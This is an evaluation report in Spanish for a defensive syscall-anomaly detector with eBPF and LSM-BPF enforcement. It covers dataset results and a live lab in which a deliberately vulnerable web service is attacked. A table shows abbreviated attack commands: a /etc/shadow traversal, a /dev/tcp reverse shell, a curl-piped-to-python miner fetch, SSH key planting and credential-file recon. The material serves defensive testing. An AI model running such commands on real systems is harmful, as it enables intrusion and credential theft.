# Evidencia · Fase 1

Mediciones de la fase 1 contra los criterios fijados **antes de medir** en
[`fase1.md`](fase1.md). Todo se reproduce con los comandos de cada sección; los
ficheros en bruto están en [`evidence/`](evidence/).

**En una línea**: la puerta 1 no está cruzada. Offline, la 1a (ADFA-LD) falla por poco en
falsos positivos y la 1a′ (PLAID, datos nuevos) falla en detección. En vivo, la 1b
(laboratorio eBPF) pasa en el segundo intento, y con la mejora 1 (la ley bloquea en el
kernel con LSM-BPF) la contención sube de 4 a 6 de 6 ataques.
Detalle y resumen [al final](#resumen-de-la-puerta-1).

## Puerta 1a · ADFA-LD — **no cruzada**

### Resultado oficial (mitad de prueba, primera y única ejecución con la configuración fijada)

`helix eval adfa lab/data/adfa/ADFA-LD --half test --calibrate dev` (y `--calibrate cv`),
orden 6, ventana 200, evidencia [1, 1, 10, 30].
Brutos: [`adfa-test-dev-calibration.json`](evidence/adfa-test-dev-calibration.json),
[`adfa-test-cv-calibration.json`](evidence/adfa-test-cv-calibration.json).

| Criterio | Calibración enmendada (dev) | Calibración original (CV) | Umbral |
|---|---|---|---|
| Procesos normales que llegan a limitar o más | **1,19 %** (26 de 2186) ✗ | **1,05 %** (23) ✗ | ≤ 1 % |
| Procesos normales que llegan a aislar | **0,37 %** (8) ✗ | 0,00 % ✓ | ≤ 0,25 % |
| Ataques (ejecuciones) que llegan a limitar o más | 100 % (30/30) ✓ | 100 % (30/30) ✓ | ≥ 90 % |

Por tipo de ataque, limitar o más: Adduser 5/5 · Hydra_FTP 5/5 · Hydra_SSH 5/5 ·
Java_Meterpreter 5/5 · Meterpreter 5/5 · Web_Shell 5/5. AUC por traza 0,794. Latencia
mediana hasta limitar: 184 llamadas del proceso.

**Lectura honesta**: detecta todos los ataques reales, pero los falsos positivos se pasan
del criterio por poco (1,05–1,19 % frente a ≤ 1 %), y aislar con calibración enmendada
también falla. La puerta no está cruzada.

### Lo que hay detrás (todo mirado solo en desarrollo)

1. **Primera configuración (ventana 20): detecta 0/30 ataques en desarrollo.**
   [`adfa-dev-first-run-window20.md`](evidence/adfa-dev-first-run-window20.md).
2. **Exploración de estadísticos** ([`adfa-dev-explore.md`](evidence/adfa-dev-explore.md)): con
   umbral al 1 % de normales de desarrollo, la sorpresa media de toda la traza tiene
   AUC 0,847 y la ventana de 20, solo 0,649. Los ataques de ADFA-LD son desviaciones
   *sostenidas*, no ráfagas. La ventana de 200 llamadas queda casi a la par de la media
   completa (AUC 0,811) y se puede calcular en línea sin diluirse en procesos largos.
3. **Barrido** ([`adfa-dev-sweep.md`](evidence/adfa-dev-sweep.md)): ventana 100 → 30–40 % de
   ataques; 200 → 97–100 %.
4. **Enmienda 1**: el salto entre ventanas 150 y 200 venía de la calibración. Los cuantiles
   del 0,5 % estimados con 833 trazas dependen de unas 4 trazas atípicas. Se pasó a
   calibrar sobre las normales de desarrollo, antes de abrir la prueba (ver
   [`fase1.md`](fase1.md)).

### Por qué falla: diagnóstico posterior (sin reajustar nada)

- **Los falsos positivos no vienen en racimos**: los 26 de prueba tienen 23 arranques
  distintos (primeras 12 llamadas), así que no hay un programa repetido que los infle.
- **Calibrar un cuantil del 0,5 % con unas 2000 trazas tiene mucho error.** En desarrollo,
  con los umbrales calibrados ahí mismo, salta el 0,46 % (10 procesos); en prueba, el
  1,19 % (26). La cola de puntuaciones normales es densa justo en el umbral y unos pocos
  procesos más o menos mueven el porcentaje.
- **La detección por ejecución se apoya en un proceso por ataque**: con el 0,25 % de
  normales, el 9,5 % de los procesos de ataque salta, y casi siempre uno por ejecución.
  ADFA-LD graba todos los procesos de la máquina durante el ataque y la mayoría son
  normales. «100 % de ataques» significa «al menos un proceso de cada ataque», no «todo
  el ataque».

**Lección para el despliegue**: calibrar con margen (apuntar a la mitad de la tasa
tolerada) o con muchos más datos normales. No se puede validar en ADFA-LD sin una mitad
de prueba nueva, que este conjunto no tiene.

### Medida secundaria tras los cambios del laboratorio

El laboratorio en vivo (puerta 1b) obligó a cambiar el motor: evidencia *consecutiva* en
vez de acumulada, un suelo de efecto mínimo para los umbrales y herencia solo de las
medidas con efecto. Se volvió a pasar ADFA-LD **sabiendo que su mitad de prueba ya se
había visto**, solo para comprobar que el cambio no rompe nada:
[`adfa-test-dev-calibration-v2.json`](evidence/adfa-test-dev-calibration-v2.json),
[`adfa-test-cv-calibration-v2.json`](evidence/adfa-test-cv-calibration-v2.json).

| | Dev (enmendada) | CV (original) |
|---|---|---|
| Normales en limitar o más | 1,19 % | 1,10 % |
| Normales en aislar | 0,37 % | 0,00 % |
| Ataques en limitar o más | 100 % | 100 % |

Misma conclusión: detecta, pero los falsos positivos siguen justo por encima del criterio.

### Contexto

Las cifras publicadas sobre ADFA-LD (citadas de memoria, conviene verificarlas) están
en el rango de AUC 0,8–0,95 por traza, con los modelos neuronales (LSTM) arriba. Un
modelo de n-gramas de 6 llamadas con AUC ~0,80 es un punto de partida razonable y
explicable, no el estado del arte.

## Puerta 1a′ · PLAID (datos nuevos) — **no cruzada**

Protocolo fijado antes de medir en [`fase1.md`](fase1.md). PLAID se tomó de la versión
codificada de DongTing (Zenodo 6627050, CC-BY-4.0) y se exportó con `lab/plaid.sh`. Sus
ficheros son pickle y se cargaron con un deserializador limitado a `numpy.dtype`,
`numpy.ndarray` y `_reconstruct`; antes se comprobó con `pickletools`, sin ejecutar nada,
que no importan nada más. La disposición de las cuatro listas se verificó con ADFA-LD:
las 746 longitudes de su lista [3] coinciden una a una con las de los ataques reales, y
eso deshizo una suposición mía equivocada.

**Elección de la ventana, solo con desarrollo**
([`plaid-dev-select.md`](evidence/plaid-dev-select.md)):

| Ventana | AUC | Normales en limitar+ | Ataques en limitar+ |
|---|---|---|---|
| 50 | 0,911 | 0,35 % | 26,7 % ← elegida por la regla |
| 100 | 0,883 | 0,00 % | 22,7 % |
| 200 | 0,828 | 0,00 % | 15,2 % |

**Mitad de prueba, una sola ejecución** ([`plaid-test.md`](evidence/plaid-test.md),
[`plaid-test.json`](evidence/plaid-test.json)), con 572 normales y 572 ataques:

| Criterio | Resultado | Umbral |
|---|---|---|
| Trazas normales en limitar o más | **0,35 %** (2) ✓ | ≤ 1 % |
| Trazas normales en aislar | **0,00 %** ✓ | ≤ 0,25 % |
| Trazas de ataque en limitar o más | **21,5 %** (123) ✗ | ≥ 90 % |

AUC por traza 0,926. Por niveles, las trazas de ataque que llegan a registrar son el
34 %, a vigilar el 27 %, a limitar el 22 % y a aislar el 9 %.

**Lectura honesta.**

- Falla al revés que ADFA-LD. Allí los ataques se detectaban (por ejecución) y los falsos
  positivos se pasaban por poco; aquí los falsos positivos sobran de margen y la detección
  se queda en una de cada cinco trazas.
- La AUC alta indica que el modelo **sí ordena** bien lo raro por encima de lo normal. Lo
  que falla es el punto de trabajo: con umbrales calibrados para muy pocos falsos
  positivos y trazas cortas (mediana de unas 61 llamadas), la mayoría de los ataques no
  sostiene la evidencia que pide limitar.
- La unidad es la traza, más estricta que la ejecución de la 1a. No se sabe cuántas de las
  1145 trazas de ataque de PLAID son el proceso malicioso en sí y cuántas son procesos
  normales grabados durante el ataque, como pasaba en ADFA-LD.
- Igual que en ADFA-LD, la versión codificada pierde qué programa produjo cada traza, y
  eso obliga a usar un único modelo general. Es la limitación que más pesa: en vivo,
  helix juzga cada programa con su propio modelo.

**Qué haría falta para una prueba justa**: un conjunto con nombres de proceso. El
candidato es **LID-DS 2021** (servicios reales, con hilo y programa en cada llamada). Solo
se distribuye por Proton Drive, que no se puede descargar por script: hay que bajarlo a
mano desde el navegador.

## Puerta 1b · Laboratorio en vivo con eBPF

Montaje: contenedor Ubuntu 24.04 privilegiado sobre el kernel 6.18 de WSL2 (Docker
Desktop), con bpftrace 0.20.2 como sensor y cgroups v2 como actuadores. Un servicio web
en Python con dos fallos deliberados (traversal en `/notes/` e inyección de comandos en
`/tools/wordcount`) recibe tráfico legítimo (8 peticiones/s: notas, recuento de palabras
y subidas). Después recibe cinco ataques reales lanzados desde fuera de su cgroup:

| Ataque | Qué hace |
|---|---|
| traversal | `GET /notes/..%2F..%2F..%2Fetc%2Fshadow`: el propio servidor lee `/etc/shadow`, sin procesos nuevos |
| reverse_shell | inyección → `nohup bash -i >& /dev/tcp/…:4444`, y el atacante teclea `id`, `cat /etc/passwd`… |
| miner | inyección → `curl …/miner.py \| python3 -`: calcula hashes y envía *shares* a un pool en :3333 |
| persistence | inyección → planta una clave en `/root/.ssh/authorized_keys` |
| recon | inyección → `find / -name "*.pem"`, `cat /etc/passwd` |

### Pasadas de desarrollo (cortas: 60 s de aprendizaje y 45 s de ventana tranquila)

Cada una destapó un fallo que la evaluación con ADFA-LD no podía ver:

| Pasada | Qué falló | Arreglo |
|---|---|---|
| smoke1 | bpftrace informa PID **globales** y el contenedor vive en un espacio de nombres de PID anidado (nivel 4 en WSL2), así que `/proc` no encontraba nada, los hilos del servidor salían como programa "?" y **todas** las medidas fallaban (en voz alta, como manda R4). La shell inversa llegó al atacante. | El sensor traduce con `curtask->thread_pid->numbers[level]`; las bifurcaciones salen de `kprobe:wake_up_new_task` |
| smoke1 | Umbrales de 0,05 bits/llamada: el tráfico era tan regular que cualquier variación parecía anómala | Suelo de efecto mínimo |
| smoke1 | El hilo principal del servidor (de vida larga) iba sumando rarezas sueltas hasta el umbral, y todos sus hilos heredaban el nivel | Evidencia *consecutiva*; solo se heredan limitar y aislar |
| smoke2 | La ley detectaba el traversal pero la medida fallaba: el hilo que leyó `/etc/shadow` ya había terminado cuando helix actuó, y el proceso se resolvía a partir del hilo | El sensor informa del tgid de cada tarea al nacer |
| smoke3 | **Autoinmunidad causada por la propia medida**: al liberar el servidor congelado, la avalancha de peticiones encoladas y de clientes que ya se habían ido parecía anómala, y el servidor se volvía a congelar en bucle. La inyección de la shell inversa se retrasó tanto que las órdenes del atacante, ya en el búfer, se ejecutaron antes de la medida. | Convalecencia tras una reversión humana (R10) |
| smoke4 | Todo en verde; contención 4/6 | — |

También aparecieron problemas de entorno, apuntados en `~/dev/papercuts.md`: tracefs sin
montar dentro del contenedor y CRLF metido por ediciones con Python en Windows (ahora
`check.sh` lo vigila).

### Intento 1 (`gate-1b`, 300 s + 300 s): **no cruzada**

Brutos: [`evidence/lab-gate-1b-attempt1/`](evidence/lab-gate-1b-attempt1/) (informe, auditoría
completa, alertas y lo que vio el atacante).

| Criterio | Resultado | Umbral |
|---|---|---|
| Ataques que llegan a limitar o más | **4 de 5** ✗ (el traversal, no) | 5 de 5 |
| Procesos legítimos en limitar o más durante 305 s de tráfico no visto | **9** ✗ (1 de raíz y 8 que heredaron la medida) | 0 |
| Cadena de auditoría íntegra | sí ✓ | sí |
| Reversiones que liberaron el proceso | 2 de 2 ✓ | todas |

**Qué pasó.** El hilo principal del servidor (`poll → accept4 → getsockname → clone3`)
llegó a limitar con 2,7 bits/llamada y después a aislar con 6,0, *según su propio perfil
de python3*. Así que el servidor estaba congelado cuando llegó el traversal, y ese ataque
ni se sirvió ni se detectó.

**Causa, comprobada en el perfil guardado**: el modelo de `python3` no contenía *ni
una sola vez* `accept4`. `learn` apartaba para calibrar una de cada tres trazas, y el
hilo principal es una sola traza de 26 406 llamadas que cayó entera del lado de
calibración. En las pasadas cortas cayó del lado bueno por azar (una probabilidad de 2
entre 3 cada vez).

**Lo que sí funcionó en este intento**: la shell inversa (dos veces), el minero y el
reconocimiento se detectaron y se contuvieron (el atacante recibió el prompt, pero ni
`id` ni `/etc/passwd`; 0 shares en el pool; `find` congelado antes de devolver nada). La
repetición de la shell inversa se reconoció por memoria inmunológica. La persistencia la
detectó la ley, pero la clave quedó plantada, porque `echo >>` termina antes de que
llegue la medida.

**Cambio para el intento 2** (escrito en `fase1.md` antes de lanzarlo): partir la captura
en el tiempo, no por trazas.

### Intento 2 (`gate-1b-2`): **cruzada**

Brutos: [`evidence/lab-gate-1b-attempt2/`](evidence/lab-gate-1b-attempt2/).

| Criterio | Resultado | Umbral |
|---|---|---|
| Ataques que llegan a limitar o más | **5 de 5** ✓ (los 5 llegan a aislar) | 5 de 5 |
| Procesos legítimos en limitar o más durante 300 s de tráfico no visto | **0** ✓ (2427 peticiones; una sola entrada en «registrar») | 0 |
| Cadena de auditoría íntegra | sí ✓ (64 entradas, `helix audit verify`) | sí |
| Reversiones que liberaron el proceso | 1 de 1 ✓ (con convalecencia) | todas |

El sensor observó 412 685 llamadas durante la vigilancia sin perder ningún evento. La
repetición de la shell inversa se reconoció por **memoria inmunológica** («repite 4
secuencias de una amenaza ya confirmada») en vez de esperar a acumular evidencia.

| Ataque | Quién lo para | ¿Contenido? (lo que obtuvo el atacante) |
|---|---|---|
| traversal | la ley (`no process can read /etc/shadow`) congela el servidor | **no**: `/etc/shadow` ya había salido en la respuesta |
| reverse_shell | el motor: `bash` a 6,1 bits/llamada | sí: prompt, pero ni `id` ni `/etc/passwd` |
| miner | el motor: `curl` a 5,6 bits/llamada; el `python3` del minero, después | sí: 0 shares en el pool |
| persistence | la ley (`no process can write /root/.ssh/**`) | **no**: la clave quedó plantada |
| recon | el motor: `find` a 6,9 bits/llamada | sí: no volvió nada |
| reverse_shell (repetida) | memoria inmunológica | sí |

**Lectura honesta.**

- Pasa en el segundo intento, después de un cambio motivado por el fallo del primero.
  Ese cambio se escribió antes de lanzarlo, y este es el último intento de la sesión.
- **Contención: 4 de 6.** Los dos ataques que para la ley (traversal y persistencia) se
  detectan *después* de la llamada: el dato ya salió y la clave ya se escribió. La ley de
  la fase 1 reacciona, no previene. El kernel tiene LSM-BPF activo (`lsm=…,bpf`), así que
  la prevención es el siguiente paso natural.
- Es **un** laboratorio sintético: un servicio, tráfico generado con semilla fija y
  ataques con guion. Que no haya falsos positivos en 300 s no garantiza que no los haya
  en días de uso real.
- Las medidas por comportamiento llegaron a tiempo porque los ataques de este laboratorio
  hacen cientos de llamadas raras (bash interactivo, el intérprete de python arrancando,
  `find` recorriendo el disco). Una acción de una sola llamada (`echo >> fichero`) no da
  margen.

## Mejora 1 · prevención con LSM-BPF — **cumplida**

Criterios fijados antes de escribir el código, en [`fase1.md`](fase1.md). Ahora la ley
tiene un brazo en el kernel: `helix-enforcer` (`enforcer/`, C con libbpf) engancha
`lsm/file_open` y `lsm/socket_connect` y devuelve `-EPERM` antes de que la llamada surta
efecto, solo para tareas de los cgroups vigilados. De las 6 reglas de `lab/policy.hx`, 5 se
bloquean en el kernel; `/etc/cron*/**` sigue siendo reactiva porque tiene un comodín a
mitad de ruta.

**Autoprueba del enforcer solo**, sin helix
([`enforcer-selftest.txt`](evidence/enforcer-selftest.txt)). Dentro del cgroup vigilado
bloquea leer `/etc/shadow` (también por `/srv/../etc/../etc/shadow`), escribir en
`/root/.ssh/` y conectar al puerto 25, y respeta las reglas por programa (`cat` sí,
`head` no). Fuera de ese cgroup no cambia nada.

**Pasada medida (`gate-1b-lsm`)**, con la misma configuración que el intento 2. Brutos en
[`evidence/lab-gate-1b-lsm/`](evidence/lab-gate-1b-lsm/).

| Criterio | Resultado |
|---|---|
| Los cuatro criterios de la puerta 1b | ✓ 5/5 detectados; 0 escaladas de ningún nivel en 300 s de tráfico no visto (2434 peticiones); auditoría íntegra (63 entradas); reversión correcta |
| Traversal: el atacante no recibe `/etc/shadow` | ✓ recibe `no such note`: el `open` del servidor falló con `EPERM` |
| Persistencia: la clave no queda en `authorized_keys` | ✓ |
| Alcance: fuera de los cgroups vigilados, `/etc/shadow` se sigue leyendo | ✓ antes y después de los ataques |

**Contención: 6 de 6** (antes, 4 de 6). Los dos ataques que antes se colaban los para ahora
el kernel, y helix aísla el proceso que lo intentó.

**Lo que no cubre** (está en `ARCHITECTURE.md`):

- Con `O_CREAT`, el kernel crea el fichero vacío antes de `file_open`. Falta el gancho
  `inode_create`, así que `authorized_keys` puede quedar creado, pero vacío.
- `mkdir`, `rename` y `exec` no se bloquean.
- Es una sola pasada en un laboratorio sintético.

## Resumen de la puerta 1

| | Resultado |
|---|---|
| 1a · ADFA-LD | **no cruzada**: detecta el 100 % de los ataques, pero los falsos positivos quedan en el 1,05–1,19 % frente al ≤ 1 % pedido |
| 1b · laboratorio eBPF | **cruzada** en el segundo intento (5/5 detectados, 0 falsos positivos), con una contención de 4 de 6 |
| Mejora 1 · LSM-BPF | **cumplida**: contención de 6 de 6, y el bloqueo no sale de los cgroups vigilados |
| 1a′ · PLAID (datos nuevos) | **no cruzada**: 0,35 % de falsos positivos (✓), pero solo el 21,5 % de las trazas de ataque llega a limitar (✗); AUC 0,926 |

**La puerta 1 no está cruzada**: las dos pruebas offline fallan, cada una por un lado.
Según la regla del whitepaper («cada fase solo empieza cuando se cruza su puerta»), la
fase 2 no debería empezar todavía. Lo que falta, por orden de impacto:

1. Una prueba offline con nombres de programa (LID-DS 2021, que hay que bajar a mano).
   Con un único modelo general, helix falla en ADFA-LD y en PLAID por lados opuestos, y
   ninguno de los dos conjuntos permite juzgarlo como trabaja en vivo.
2. Repetir el laboratorio con más servicios y más tiempo, y con un sensor CO-RE propio en
   vez de bpftrace (el enforcer ya demuestra que la cadena libbpf + CO-RE funciona en
   este kernel).
3. Cerrar los huecos del bloqueo: `inode_create`, `path_mkdir`, `path_rename` y
   `bprm_check_security` (`exec`).
